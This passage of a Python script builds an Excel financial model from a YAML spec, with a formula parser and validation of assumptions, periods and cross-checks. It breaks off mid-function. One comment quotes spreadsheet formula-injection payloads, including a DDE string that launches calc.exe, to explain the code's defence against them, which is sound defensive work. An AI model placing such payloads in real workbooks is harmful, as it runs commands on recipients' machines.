#!/usr/bin/env python3
"""Build a live-formula Excel model from an assumption spec.

Every number lives on the Assumptions sheet as a named cell. Every cell on the
Calculation sheet is an Excel formula referencing those names. Nothing is
pre-computed and pasted.

Usage:
    python3 scripts/build_model.py --spec model.yaml --out model.xlsx
    python3 scripts/build_model.py --spec model.yaml --check
    python3 scripts/build_model.py --example-spec starter.yaml
    python3 scripts/build_model.py --verify
"""

from __future__ import annotations

import argparse
import contextlib
import decimal
import difflib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

SKILL_ROOT = Path(__file__).resolve().parent.parent
EXAMPLE_SPEC = SKILL_ROOT / "assets" / "example-spec.yaml"

try:
    import yaml
except ImportError:  # pragma: no cover
    sys.stderr.write("PyYAML is required and was not found in this environment.\n")
    raise SystemExit(2)

try:
    import openpyxl
    from openpyxl.comments import Comment
    from openpyxl.styles import Alignment, Border, Font, PatternFill, Side
    from openpyxl.utils import get_column_letter
    from openpyxl.workbook.defined_name import DefinedName
except ImportError:  # pragma: no cover
    sys.stderr.write("openpyxl is required and was not found in this environment.\n")
    raise SystemExit(2)


# --------------------------------------------------------------------------
# failure handling
# --------------------------------------------------------------------------

class SpecError(Exception):
    """A problem with the spec that the user must fix."""


def die(msg: str, code: int = 2) -> None:
    sys.stderr.write(f"build_model: {msg}\n")
    raise SystemExit(code)


# --------------------------------------------------------------------------
# palette (white-label, legible on screen and in print)
# --------------------------------------------------------------------------

INK = "1F2430"
MUTED = "5A6472"
RULE = "C9CFD8"
INPUT_TEXT = "0B5FA5"
INPUT_FILL = "EAF3FB"
WARN_TEXT = "8A5A00"
WARN_FILL = "FCF0D4"
BAND_FILL = "F4F6F9"
BASE_FILL = "DCE9DC"      # base row / base column of the sensitivity grid
CENTRE_FILL = "C6DCC6"    # the one cell that must equal the base case
OUT_FILL = "E7EFE7"       # output block on the Calculation sheet

FONT = "Arial"

THIN = Side(style="thin", color=RULE)
BOX = Border(left=THIN, right=THIN, top=THIN, bottom=THIN)
UNDER = Border(bottom=Side(style="thin", color=INK))
OVER = Border(top=Side(style="thin", color=INK))

NUMBER_FORMATS = {
    "money": '#,##0;(#,##0)',
    "money2": '#,##0.00;(#,##0.00)',
    "percent": '0.0%',
    "percent2": '0.00%',
    "number": '#,##0.00',
    "integer": '#,##0',
    "multiple": '0.00"x"',
}
CURRENCY_SYMBOLS = {"USD": "$", "EUR": "€", "GBP": "£", "CHF": "CHF ",
                    "JPY": "¥", "AUD": "$", "CAD": "$", "SGD": "$"}

CONFIDENCE_ORDER = {"low": 0, "medium": 1, "high": 2}


# --------------------------------------------------------------------------
# text safety: no user-supplied string may become a live formula
# --------------------------------------------------------------------------
# openpyxl infers data_type='f' for any string starting '='. A label, source,
# title or note pasted from another document can therefore carry =WEBSERVICE(),
# =HYPERLINK() or the DDE payload =cmd|'/c calc.exe'!A1 into a workbook the user
# emails onward. Every non-formula string in this file goes through put_text(),
# which pins data_type='s' so the cell holds the characters and nothing runs.

_INERT_PREFIX = ("=", "+", "@", "\t", "\r")


def inert(value) -> str:
    """Normalise a user-supplied value to a string with no control characters."""
    s = "" if value is None else str(value)
    return s.replace("\x00", "").replace("\r\n", " ").replace("\r", " ")


def is_formula_like(s: str) -> bool:
    if not s:
        return False
    if s[0] in _INERT_PREFIX:
        return True
    return s[0] == "-" and not s[1:2].isdigit() and s[1:2] != "."


def put_text(ws, row: int, col: int, value):
    """Write user-supplied text so it can never become a live formula or DDE link."""
    s = inert(value)
    c = ws.cell(row=row, column=col)
    c.value = s
    if is_formula_like(s):
        c.data_type = "s"   # survives save; Excel and LibreOffice show the literal text
    return c


def put_at(ws, coord: str, value):
    cell = ws[coord]
    return put_text(ws, cell.row, cell.column, value)


# --------------------------------------------------------------------------
# formula language: parser
# --------------------------------------------------------------------------

TOKEN_RE = re.compile(
    r"\s*(?:(?P<num>\d+\.?\d*(?:[eE][-+]?\d+)?)"
    r"|(?P<name>[A-Za-z_][A-Za-z0-9_]*)"
    r"|(?P<op>\*\*|[-+*/^(),]))"
)

PERIOD_FUNCS = {"prev", "sum", "average", "first", "last"}
SCALAR_FUNCS = {"min", "max", "abs", "round"}
EXCEL_FUNC = {"min": "MIN", "max": "MAX", "abs": "ABS", "round": "ROUND",
              "sum": "SUM", "average": "AVERAGE"}

PREC = {"+": 1, "-": 1, "*": 2, "/": 2, "^": 3}


def tokenize(src: str, where: str) -> list[tuple[str, str]]:
    out: list[tuple[str, str]] = []
    pos = 0
    while pos < len(src):
        if src[pos].isspace():
            pos += 1
            continue
        m = TOKEN_RE.match(src, pos)
        if not m or m.end() == pos:
            raise SpecError(
                f"{where}: cannot read the formula at character {pos + 1} "
                f"({src[pos]!r}). Allowed: names, numbers, + - * / ^ ( ) ,"
            )
        pos = m.end()
        for kind in ("num", "name", "op"):
            val = m.group(kind)
            if val is not None:
                out.append(("op" if val == "**" else kind, "^" if val == "**" else val))
                break
    return out


class Parser:
    def __init__(self, src: str, where: str):
        self.src = src
        self.where = where
        self.toks = tokenize(src, where)
        self.i = 0

    def peek(self):
        return self.toks[self.i] if self.i < len(self.toks) else (None, None)

    def take(self):
        tok = self.peek()
        self.i += 1
        return tok

    def expect(self, val: str):
        kind, got = self.take()
        if got != val:
            raise SpecError(
                f"{self.where}: expected {val!r} in {self.src!r}, found {got!r}." + self.hint())

    def hint(self) -> str:
        if self.src.count("(") != self.src.count(")"):
            return (" The brackets do not balance. If you wrote this inside YAML flow style "
                    "{name: x, formula: y}, a comma inside a function such as max(a, b) splits "
                    "the mapping. Quote the formula, or use block style.")
        return ""

    def parse(self):
        node = self.expr()
        if self.i != len(self.toks):
            raise SpecError(f"{self.where}: trailing text in formula {self.src!r}." + self.hint())
        return node

    def expr(self):
        node = self.term()
        while self.peek()[1] in ("+", "-"):
            op = self.take()[1]
            node = ("bin", op, node, self.term())
        return node

    def term(self):
        node = self.unary()
        while self.peek()[1] in ("*", "/"):
            op = self.take()[1]
            node = ("bin", op, node, self.unary())
        return node

    def unary(self):
        if self.peek()[1] in ("-", "+"):
            op = self.take()[1]
            node = self.unary()
            return ("neg", node) if op == "-" else node
        return self.power()

    def power(self):
        node = self.primary()
        if self.peek()[1] == "^":
            self.take()
            return ("bin", "^", node, self.unary())
        return node

    def primary(self):
        kind, val = self.take()
        if kind is None:
            raise SpecError(f"{self.where}: formula {self.src!r} ends unexpectedly." + self.hint())
        if kind == "num":
            return ("num", float(val))
        if kind == "name":
            if self.peek()[1] == "(":
                self.take()
                args = []
                if self.peek()[1] != ")":
                    args.append(self.expr())
                    while self.peek()[1] == ",":
                        self.take()
                        args.append(self.expr())
                self.expect(")")
                return ("call", val.lower(), args)
            return ("name", val)
        if val == "(":
            node = self.expr()
            self.expect(")")
            return ("paren", node)
        raise SpecError(f"{self.where}: unexpected {val!r} in formula {self.src!r}")


def walk_names(node, inside_prev=False):
    """Yield (name, inside_lag) for every bare name reference."""
    kind = node[0]
    if kind == "name":
        yield node[1], inside_prev
    elif kind == "paren":
        yield from walk_names(node[1], inside_prev)
    elif kind == "neg":
        yield from walk_names(node[1], inside_prev)
    elif kind == "bin":
        yield from walk_names(node[2], inside_prev)
        yield from walk_names(node[3], inside_prev)
    elif kind == "call":
        lag = inside_prev or node[1] == "prev"
        for arg in node[2]:
            yield from walk_names(arg, lag)


def walk_unaggregated_names(node, covered=False):
    """Yield every name not enclosed in a function that picks or spans a period.

    A bare calculation-row name renders as the first period. In an output that is
    period 1 presented as the headline, which is why the name has to sit inside
    prev(), sum(), average(), first(), last(), or a one-argument min()/max().
    """
    kind = node[0]
    if kind == "name":
        if not covered:
            yield node[1]
    elif kind in ("paren", "neg"):
        yield from walk_unaggregated_names(node[1], covered)
    elif kind == "bin":
        yield from walk_unaggregated_names(node[2], covered)
        yield from walk_unaggregated_names(node[3], covered)
    elif kind == "call":
        picks = node[1] in PERIOD_FUNCS or (node[1] in ("min", "max") and len(node[2]) == 1)
        for arg in node[2]:
            yield from walk_unaggregated_names(arg, covered or picks)


def walk_calls(node):
    kind = node[0]
    if kind == "call":
        yield node[1], node[2]
        for arg in node[2]:
            yield from walk_calls(arg)
    elif kind in ("paren", "neg"):
        yield from walk_calls(node[1])
    elif kind == "bin":
        yield from walk_calls(node[2])
        yield from walk_calls(node[3])


def walk_numbers(node):
    kind = node[0]
    if kind == "num":
        yield node[1]
    elif kind in ("paren", "neg"):
        yield from walk_numbers(node[1])
    elif kind == "bin":
        yield from walk_numbers(node[2])
        yield from walk_numbers(node[3])
    elif kind == "call":
        for arg in node[2]:
            yield from walk_numbers(arg)


def fmt_num(v: float) -> str:
    if v == int(v):
        return str(int(v))
    return repr(v)


# --------------------------------------------------------------------------
# spec model
# --------------------------------------------------------------------------

@dataclass
class Assumption:
    name: str
    label: str
    value: Any
    unit: str
    source: str
    confidence: str
    changes: str
    fmt: str
    is_text: bool
    row: int = 0

    @property
    def sourced(self) -> bool:
        return bool(str(self.source).strip()) and str(self.source).strip().lower() not in (
            "none", "unknown", "n/a", "na", "tbd", "?")


@dataclass
class Line:
    name: str
    label: str
    formula: str
    first_formula: str | None
    unit: str
    fmt: str
    ast: Any = None
    first_ast: Any = None
    row: int = 0
    is_output: bool = False
    helper: bool = False


@dataclass
class CrossCheck:
    """Two derivations of the same quantity, written into the workbook as live formulas.

    The model asserts they are the same number. If they are not, the build stops
    unless the user has decided which one is the input and said so in `resolution`.
    """
    label: str
    tolerance: float
    resolution: str
    derived: Line
    stated: Line
    row: int = 0


@dataclass
class Model:
    title: str
    currency: str
    periods: list[str]
    assumptions: list[Assumption]
    lines: list[Line]
    outputs: list[Line]
    structural: list[float]
    sens: dict
    spec_name: str
    notes: str = ""
    warnings: list[str] = field(default_factory=list)
    checks: list[CrossCheck] = field(default_factory=list)
    checks_declared: bool = False
    grid_chars: int = 0          # longest sensitivity cell formula, measured while writing

    def by_name(self, name: str):
        for a in self.assumptions:
            if a.name == name:
                return a
        for line in self.lines:
            if line.name == name:
                return line
        for out in self.outputs:
            if out.name == name:
                return out
        return None


NAME_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]{0,60}$")
CELLREF_RE = re.compile(r"^[A-Za-z]{1,3}[1-9][0-9]{0,6}$")   # AA0 is not a cell; row 0 does not exist
RESERVED = {"r", "c", "true", "false", "if", "and", "or", "not"}


def check_name(name: str, kind: str) -> None:
    if not isinstance(name, str) or not NAME_RE.match(name):
        raise SpecError(
            f"{kind} name {name!r} is not usable as an Excel defined name. "
            "Use letters, digits and underscores, starting with a letter.")
    if CELLREF_RE.match(name):
        raise SpecError(
            f"{kind} name {name!r} looks like a cell reference (for example A1) and "
            "Excel will reject it as a defined name. Rename it.")
    if name.lower() in RESERVED:
        raise SpecError(f"{kind} name {name!r} is reserved in Excel. Rename it.")
    if name.lower() in PERIOD_FUNCS | SCALAR_FUNCS:
        raise SpecError(f"{kind} name {name!r} collides with a formula function. Rename it.")


def as_str(v, default="") -> str:
    if v is None:
        return default
    return str(v).strip()


class _StrictLoader(yaml.SafeLoader):
    """SafeLoader that refuses duplicate keys instead of silently keeping the last."""


def _no_duplicates(loader, node, deep=False):
    seen = set()
    for k, _v in node.value:
        key = loader.construct_object(k, deep=deep)
        if key in seen:
            raise SpecError(
                f"the spec defines {key!r} twice in the same block. YAML silently keeps only "
                "the last one, so the first formula or value would vanish without a word. "
                "Delete one of them.")
        seen.add(key)
    return yaml.SafeLoader.construct_mapping(loader, node, deep)


_StrictLoader.add_constructor(
    yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, _no_duplicates)


def load_spec(path: Path) -> dict:
    if not path.exists():
        die(f"spec file not found: {path}")
    if path.is_dir():
        die(f"{path} is a directory. Pass the spec file itself, for example {path}/model-spec.yaml")
    try:
        text = path.read_text(encoding="utf-8")
    except UnicodeDecodeError:
        die(f"{path.name} is not UTF-8 text. The spec must be a plain YAML or JSON file; "
            "re-save it as UTF-8 (this is not an .xlsx, a UTF-16 file or a binary).")
    except OSError as exc:
        die(f"could not read {path}: {exc.strerror or exc}")
    try:
        if path.suffix.lower() == ".json":
            data = json.loads(text)
        else:
            data = yaml.load(text, Loader=_StrictLoader)
    except SpecError as exc:
        die(f"{path.name}: {exc}")
    except Exception as exc:
        die(f"could not read spec {path.name}: {exc}")
    if not isinstance(data, dict):
        die(f"spec {path.name} must be a mapping with keys: model, assumptions, calculations, outputs, sensitivity")
    return data


# Every key this builder reads. A key outside these sets is ignored, and a key that is
# ignored in silence is the quietest defect in the whole spec: `tolerence: 0.10` leaves the
# cross-check on its 2 percent default, `first_fromula:` leaves an off-by-one in place, and
# `helper: ture` puts a working row in among the results. The build says what it ignored.
KNOWN_KEYS = {
    "spec": {"model", "structural_literals", "assumptions", "calculations", "outputs",
             "cross_checks", "sensitivity", "notes"},
    "model": {"title", "currency", "periods"},
    "assumptions": {"name", "label", "value", "unit", "format", "source", "confidence",
                    "changes", "type"},
    "calculations": {"name", "label", "formula", "first_formula", "unit", "format", "helper"},
    "outputs": {"name", "label", "formula", "unit", "format", "helper"},
    "cross_checks": {"label", "derived", "stated", "unit", "format", "tolerance", "resolution"},
    "sensitivity": {"output", "rows", "cols"},
    "axis": {"assumption", "pct", "values"},
}


def unknown_keys(item, kind: str, where: str, into: list[str]) -> None:
    """Record every key this builder does not read, with the nearest one it does."""
    if not isinstance(item, dict):
        return
    known = KNOWN_KEYS[kind]
    for key in item:
        name = as_str(key)
        if name in known:
            continue
        near_match = difflib.get_close_matches(name.lower(), sorted(known), n=1, cutoff=0.7)
        suggestion = (f" Did you mean {near_match[0]!r}?" if near_match else
                      " Nothing here reads it, so it has no effect on the workbook; delete it, "
                      "or put the thought in the spec's top-level `notes:`, which is carried onto "
                      "the Notes sheet.")
        into.append(
            f"{where} has the key {name!r}, which this builder does not use and has ignored."
            + suggestion + " Keys it reads here: " + ", ".join(sorted(known)) + ".")


def build_spec(data: dict, spec_name: str) -> Model:
    warnings: list[str] = []
    unknown_keys(data, "spec", "the spec", warnings)
    unknown_keys(data.get("model"), "model", "`model:`", warnings)
    meta = data.get("model") or {}
    if not isinstance(meta, dict):
        raise SpecError("`model:` must be a mapping (title, currency, periods).")
    title = as_str(meta.get("title"), "Model")
    currency = as_str(meta.get("currency"), "").upper()
    periods = meta.get("periods") or []
    if periods in (None, ""):
        periods = []
    if not isinstance(periods, list):
        raise SpecError("`model.periods:` must be a list of period labels, for example [Year 1, Year 2].")
    periods = [as_str(p) for p in periods]
    if len(periods) > 60:
        raise SpecError(
            f"`model.periods:` has {len(periods)} entries. A model wider than 60 columns is "
            "unreadable, will not print, and is past what this layout supports. Aggregate to "
            "years or quarters.")

    structural_raw = data.get("structural_literals") or []
    if not isinstance(structural_raw, list):
        raise SpecError("`structural_literals:` must be a list of numbers.")
    structural = []
    for s in structural_raw:
        if isinstance(s, bool) or not isinstance(s, (int, float)):
            raise SpecError(f"structural_literals entry {s!r} is not a number.")
        structural.append(float(s))

    raw_assumptions = data.get("assumptions")
    if not raw_assumptions:
        raise SpecError("`assumptions:` is empty. A model with no assumptions is not a model.")
    if not isinstance(raw_assumptions, list):
        raise SpecError("`assumptions:` must be a list.")

    assumptions: list[Assumption] = []
    seen: set[str] = set()
    for idx, item in enumerate(raw_assumptions, 1):
        if not isinstance(item, dict):
            raise SpecError(f"assumption #{idx} must be a mapping with at least name and value.")
        unknown_keys(item, "assumptions",
                     f"assumption {as_str(item.get('name')) or '#' + str(idx)!r}", warnings)
        name = as_str(item.get("name"))
        if not name:
            raise SpecError(f"assumption #{idx} has no `name`.")
        check_name(name, "Assumption")
        if name in seen:
            raise SpecError(f"assumption name {name!r} is used more than once.")
        seen.add(name)
        value = item.get("value")
        is_text = as_str(item.get("type")).lower() == "text"
        if value is None:
            raise SpecError(
                f"assumption {name!r} has no `value`. Ask the user for it; do not invent one.")
        if is_text:
            value = as_str(value)
        else:
            if isinstance(value, bool) or not isinstance(value, (int, float)):
                raise SpecError(
                    f"assumption {name!r} has value {value!r}, which is not a number. "
                    "Numbers only, or mark it `type: text` (text assumptions cannot be used in formulas).")
            value = float(value)
        fmt = as_str(item.get("format"), "").lower()
        if fmt and fmt not in NUMBER_FORMATS:
            raise SpecError(
                f"assumption {name!r} has format {fmt!r}. Allowed: {', '.join(sorted(NUMBER_FORMATS))}.")
        conf = as_str(item.get("confidence"), "unstated").lower()
        if conf not in CONFIDENCE_ORDER and conf != "unstated":
            raise SpecError(
                f"assumption {name!r} has confidence {conf!r}. Use low, medium or high.")
        assumptions.append(Assumption(
            name=name,
            label=as_str(item.get("label"), name.replace("_", " ").capitalize()),
            value=value,
            unit=as_str(item.get("unit")),
            source=as_str(item.get("source")),
            confidence=conf,
            changes=as_str(item.get("changes"), "not stated"),
            fmt=fmt or ("number" if not is_text else ""),
            is_text=is_text,
        ))

    def parse_lines(key: str, is_output: bool, raw=None) -> list[Line]:
        if raw is None:
            raw = data.get(key) or []
        if not isinstance(raw, list):
            raise SpecError(f"`{key}:` must be a list.")
        out = []
        for idx, item in enumerate(raw, 1):
            if not isinstance(item, dict):
                raise SpecError(f"{key} #{idx} must be a mapping with name and formula.")
            unknown_keys(item, key, f"{key[:-1]} {as_str(item.get('name')) or '#' + str(idx)!r}",
                         warnings)
            name = as_str(item.get("name"))
            if not name:
                raise SpecError(f"{key} #{idx} has no `name`.")
            check_name(name, key[:-1].capitalize())
            if name in seen:
                raise SpecError(f"name {name!r} is used more than once across the spec.")
            seen.add(name)
            formula = as_str(item.get("formula"))
            if not formula:
                raise SpecError(f"{key} {name!r} has no `formula`.")
            fmt = as_str(item.get("format"), "").lower()
            if fmt and fmt not in NUMBER_FORMATS:
                raise SpecError(
                    f"{key} {name!r} has format {fmt!r}. Allowed: {', '.join(sorted(NUMBER_FORMATS))}.")
            helper = item.get("helper")
            if helper is not None and not isinstance(helper, bool):
                raise SpecError(f"{key} {name!r}: `helper:` must be true or false.")
            if helper and is_output:
                raise SpecError(
                    f"output {name!r} is marked `helper: true`. Outputs are the numbers the model "
                    "exists to produce; a working row belongs in `calculations:`.")
            out.append(Line(
                name=name,
                label=as_str(item.get("label"), name.replace("_", " ").capitalize()),
                formula=formula,
                first_formula=as_str(item.get("first_formula")) or None,
                unit=as_str(item.get("unit")),
                fmt=fmt or "number",
                is_output=is_output,
                helper=bool(helper),
            ))
        return out

    lines = parse_lines("calculations", False)
    outputs = parse_lines("outputs", True)
    if not lines:
        raise SpecError("`calculations:` is empty. There is nothing to compute.")
    if not outputs:
        raise SpecError(
            "`outputs:` is empty. Name at least one headline number the model exists to produce.")

    raw_checks = data.get("cross_checks")
    checks_declared = "cross_checks" in data
    checks: list[CrossCheck] = []
    if raw_checks:
        if not isinstance(raw_checks, list):
            raise SpecError(
                "`cross_checks:` must be a list, or an empty list if no quantity in this model "
                "can be derived two ways.")
        for idx, item in enumerate(raw_checks, 1):
            if not isinstance(item, dict):
                raise SpecError(
                    f"cross_check #{idx} must be a mapping with `label`, `derived` and `stated`.")
            unknown_keys(item, "cross_checks",
                         f"cross_check {as_str(item.get('label')) or '#' + str(idx)!r}", warnings)
            label = as_str(item.get("label"))
            derived_f = as_str(item.get("derived"))
            stated_f = as_str(item.get("stated"))
            if not label:
                raise SpecError(f"cross_check #{idx} has no `label`. Name the quantity being "
                                "derived two ways, for example 'Going-in cap rate'.")
            if not derived_f or not stated_f:
                raise SpecError(
                    f"cross_check {label!r} needs both `derived:` (how this model computes the "
                    "quantity) and `stated:` (the figure the source gave you). A check with one "
                    "side is not a check.")
            fmt = as_str(item.get("format"), "").lower()
            if fmt and fmt not in NUMBER_FORMATS:
                raise SpecError(
                    f"cross_check {label!r} has format {fmt!r}. Allowed: {', '.join(sorted(NUMBER_FORMATS))}.")
            tol = item.get("tolerance", 0.02)
            if isinstance(tol, bool) or not isinstance(tol, (int, float)) or not 0 <= float(tol) < 1:
                raise SpecError(
                    f"cross_check {label!r} has tolerance {tol!r}. It is a fraction between 0 and "
                    "1: 0.02 means the two derivations may differ by 2 percent.")
            unit = as_str(item.get("unit"))
            checks.append(CrossCheck(
                label=label,
                tolerance=float(tol),
                resolution=as_str(item.get("resolution")),
                derived=Line(name=f"_cross_check_{idx}_derived", label="Derived by this model",
                             formula=derived_f, first_formula=None, unit=unit,
                             fmt=fmt or "number", is_output=True),
                stated=Line(name=f"_cross_check_{idx}_stated", label="Stated by the source",
                            formula=stated_f, first_formula=None, unit=unit,
                            fmt=fmt or "number", is_output=True),
            ))

    sens = data.get("sensitivity")
    if not isinstance(sens, dict) or not sens:
        raise SpecError(
            "`sensitivity:` is missing. Name the output and the two assumptions the user is "
            "least confident about; a model without a sensitivity table hides its own fragility.")

    unknown_keys(sens, "sensitivity", "`sensitivity:`", warnings)
    for axis in ("rows", "cols"):
        unknown_keys(sens.get(axis), "axis", f"`sensitivity.{axis}:`", warnings)

    model = Model(title=title, currency=currency, periods=periods, assumptions=assumptions,
                  lines=lines, outputs=outputs, structural=structural, sens=sens,
                  spec_name=spec_name, notes=as_str(data.get("notes")),
                  checks=checks, checks_declared=checks_declared, warnings=warnings)
    validate(model)
    return model


def period_varying_rows(m: Model) -> set[str]:
    """Calculation rows whose value is not the same in every period.

    A row varies if it looks back with prev(), if it states a separate first period,
    or if it references a row that does either. Rows built only from assumptions are
    flat across the sheet and do not vary.
    """
    varying = {line.name for line in m.lines
               if line.first_formula or any(f == "prev" for f, _ in walk_calls(line.ast))}
    changed = True
    while changed:
        changed = False
        for line in m.lines:
            if line.name in varying:
                continue
            refs = {ref for ref, _ in walk_names(line.ast)}
            if line.first_ast is not None:
                refs |= {ref for ref, _ in walk_names(line.first_ast)}
            if refs & varying:
                varying.add(line.name)
                changed = True
    return varying


def assumptions_behind(m: Model, start: Line) -> set[str]:
    """Every assumption the given line reads, directly or through the rows it references.

    Parsed ASTs only, so it must run after the parse loop in validate(). This is what
    says whether a sensitivity axis can move the number on the grid at all.
    """
    names = {a.name for a in m.assumptions}
    by_line = {line.name: line for line in m.lines + m.outputs}
    deps: set[str] = set()
    seen: set[str] = {start.name}
    stack = [start]
    while stack:
        node = stack.pop()
        for ast in (node.ast, node.first_ast):
            if ast is None:
                continue
            for ref, _lag in walk_names(ast):
                if ref in names:
                    deps.add(ref)
                elif ref in by_line and ref not in seen:
                    seen.add(ref)
                    stack.append(by_line[ref])
    return deps


def validate(m: Model) -> None:
    names = {a.name: a for a in m.assumptions}
    line_names = {line.name: line for line in m.lines}
    out_names = {o.name: o for o in m.outputs}
    n_periods = len(m.periods)
    structural = set(m.structural)

    check_lines = [side for cc in m.checks for side in (cc.derived, cc.stated)]
    check_owner = {side.name: cc for cc in m.checks for side in (cc.derived, cc.stated)}
    all_lines = m.lines + m.outputs + check_lines
    for line in all_lines:
        if line.name in check_owner:
            cc = check_owner[line.name]
            side = "derived" if line is cc.derived else "stated"
            where = f"cross_check {cc.label!r} ({side})"
        else:
            where = f"{'output' if line.is_output else 'calculation'} {line.name!r}"
        line.ast = Parser(line.formula, where).parse()
        if line.first_formula:
            if line.is_output:
                raise SpecError(f"{where}: outputs are single values and cannot have a `first_formula`.")
            line.first_ast = Parser(line.first_formula, where + " (first period)").parse()

        for ast, tag in ((line.ast, where), (line.first_ast, where + " (first period)")):
            if ast is None:
                continue
            # literals
            for num in walk_numbers(ast):
                if num not in structural:
                    raise SpecError(
                        f"{tag}: the formula contains the literal number {fmt_num(num)}. "
                        "Every number belongs on the Assumptions sheet. Add it as an assumption, "
                        f"or if it is structural (the 1 in 1+growth, 12 months, 365 days) list it "
                        f"under `structural_literals:` so it is recorded in the workbook.")
            # functions
            for fname, args in walk_calls(ast):
                if fname not in PERIOD_FUNCS | SCALAR_FUNCS:
                    raise SpecError(
                        f"{tag}: unknown function {fname}(). Allowed: "
                        f"{', '.join(sorted(PERIOD_FUNCS | SCALAR_FUNCS))}.")
                if fname in PERIOD_FUNCS:
                    if n_periods == 0:
                        raise SpecError(
                            f"{tag}: {fname}() needs periods, but `model.periods:` is empty.")
                    if len(args) != 1 or args[0][0] != "name":
                        raise SpecError(
                            f"{tag}: {fname}() takes exactly one calculation row name, "
                            f"for example {fname}(revenue).")
                    target = args[0][1]
                    if target not in line_names:
                        raise SpecError(
                            f"{tag}: {fname}({target}) refers to {target!r}, which is not a "
                            "calculation row. Period functions only work on calculation rows.")
                    if fname == "prev" and line.is_output:
                        raise SpecError(f"{tag}: prev() cannot be used in an output.")
                    if fname != "prev" and not line.is_output:
                        raise SpecError(
                            f"{tag}: {fname}() aggregates across all periods and belongs in "
                            "`outputs:`, not in a per-period calculation row.")
                if fname == "round" and len(args) not in (1, 2):
                    raise SpecError(f"{tag}: round() takes 1 or 2 arguments.")
                if fname in ("min", "max") and len(args) == 1:
                    # min(row) / max(row) over a whole calculation row: the worst period.
                    # This is how a covenant-binding ratio gets named.
                    if not line.is_output:
                        raise SpecError(
                            f"{tag}: {fname}(row) takes the {fname} across all periods and belongs "
                            f"in `outputs:`. Inside a calculation row, {fname}() compares two or "
                            f"more values in the same period: {fname}(a, b).")
                    if n_periods == 0:
                        raise SpecError(
                            f"{tag}: {fname}(row) needs periods, but `model.periods:` is empty.")
                    if args[0][0] != "name" or args[0][1] not in line_names:
                        raise SpecError(
                            f"{tag}: {fname}() with one argument takes a calculation row name and "
                            f"returns its {fname} across the periods, for example {fname}(dscr). "
                            "To compare two values in one period, give it two arguments.")
                elif fname in ("min", "max") and len(args) < 2:
                    raise SpecError(f"{tag}: {fname}() takes at least 2 arguments.")
                if fname == "abs" and len(args) != 1:
                    raise SpecError(f"{tag}: abs() takes exactly 1 argument.")
            # references
            for ref, _lag in walk_names(ast):
                target = names.get(ref) or line_names.get(ref) or out_names.get(ref)
                if target is None:
                    close = sorted(set(list(names) + list(line_names) + list(out_names)))
                    raise SpecError(
                        f"{tag}: {ref!r} is not defined. It is not an assumption, a calculation "
                        f"row or an output. Defined names are: {', '.join(close)}.")
                if isinstance(target, Assumption) and target.is_text:
                    raise SpecError(
                        f"{tag}: {ref!r} is a text assumption and cannot appear in a calculation.")
                if isinstance(target, Line) and target.is_output and not line.is_output:
                    raise SpecError(
                        f"{tag}: calculation rows cannot reference the output {ref!r}. "
                        "Outputs are computed from calculation rows, not the other way round.")

        # off-by-one guard on the first period
        if not line.is_output and n_periods:
            uses_prev = any(f == "prev" for f, _ in walk_calls(line.ast))
            if uses_prev and not line.first_formula:
                raise SpecError(
                    f"{where}: the formula uses prev() but there is no `first_formula`. "
                    "The first period has no previous period. Give the opening value explicitly.")
        if not m.periods and line.first_formula:
            raise SpecError(f"{where}: `first_formula` needs `model.periods:` to be set.")

    # first_formula that ignores terms the recurring formula obeys.
    #
    # A row whose recurring formula depends on something that changes by period (a
    # flag, a period counter, another compounding row) but whose first_formula is a
    # flat opening value computes period 1 by a different rule from every other
    # period. Nothing downstream looks wrong: the row is smooth, the totals are
    # plausible, and the model is out by one period of whatever the first_formula
    # dropped. This is the failure the Notes sheet's own check 3 points at.
    varying = period_varying_rows(m)
    for line in m.lines:
        if line.first_ast is None or not n_periods:
            continue
        drivers = sorted({ref for ref, lag in walk_names(line.ast)
                          if not lag and ref != line.name and ref in varying})
        if not drivers:
            continue
        if any(ref in varying for ref, lag in walk_names(line.first_ast) if not lag):
            continue
        raise SpecError(
            f"calculation {line.name!r}: the formula depends on "
            + ", ".join(repr(d) for d in drivers)
            + (", which changes" if len(drivers) == 1 else ", which change")
            + " from period to period, but `first_formula` is "
            f"{line.first_formula!r}, which does not mention any of them. Period 1 would then be "
            "computed by a different rule from every other period, and nothing in the workbook "
            "would look wrong. Write `first_formula` as the recurring formula with "
            f"prev({line.name}) replaced by the opening value, so the first period obeys the same "
            "terms. If the first period genuinely should ignore them, that is a second row: give "
            "the opening balance its own row, written `first_formula:` the opening value and "
            "`formula: prev(that_row)`, and point this row's `first_formula` at it. A flat "
            "opening row will not do; it is not period-aware, so this refusal would stand.")

    # an output that names a per-period row without saying which period
    #
    # A bare calculation-row name renders as the first period. On a single-column
    # model that is the only period and is right. On a model with periods it puts
    # period 1 under a heading the reader takes for the whole series, and nothing in
    # the workbook says which period is on show.
    if n_periods > 1:
        for line in m.outputs + check_lines:
            for ref in sorted(set(walk_unaggregated_names(line.ast))):
                if ref not in varying:
                    continue
                if line.name in check_owner:
                    cc = check_owner[line.name]
                    side = "derived" if line is cc.derived else "stated"
                    what = f"cross_check {cc.label!r} ({side})"
                else:
                    what = f"output {line.name!r}"
                raise SpecError(
                    f"{what} refers to the per-period row {ref!r} without saying which period, "
                    f"so it would take period 1 of {len(m.periods)} and say nothing about it. "
                    f"Name the period: first({ref}), last({ref}), sum({ref}), average({ref}), "
                    f"min({ref}) or max({ref}).")

    # circularity, ignoring lagged references
    graph: dict[str, set[str]] = {}
    for line in all_lines:
        deps = set()
        for ast in (line.ast, line.first_ast):
            if ast is None:
                continue
            for ref, lag in walk_names(ast):
                if lag:
                    continue
                if ref in line_names or ref in out_names:
                    deps.add(ref)
        graph[line.name] = deps
    state: dict[str, int] = {}

    def visit(node: str, stack: list[str]) -> None:
        if state.get(node) == 2:
            return
        if state.get(node) == 1:
            cycle = stack[stack.index(node):] + [node]
            raise SpecError(
                "circular reference: " + " -> ".join(cycle) +
                ". Excel cannot resolve this. Break the loop, or express the dependency on the "
                "previous period with prev().")
        state[node] = 1
        stack.append(node)
        for dep in sorted(graph.get(node, ())):
            visit(dep, stack)
        stack.pop()
        state[node] = 2

    for line in all_lines:
        visit(line.name, [])

    # sensitivity
    sens = m.sens
    out_name = as_str(sens.get("output"))
    if not out_name:
        raise SpecError("`sensitivity.output:` is missing. Name the output the table should vary.")
    if out_name not in out_names:
        raise SpecError(
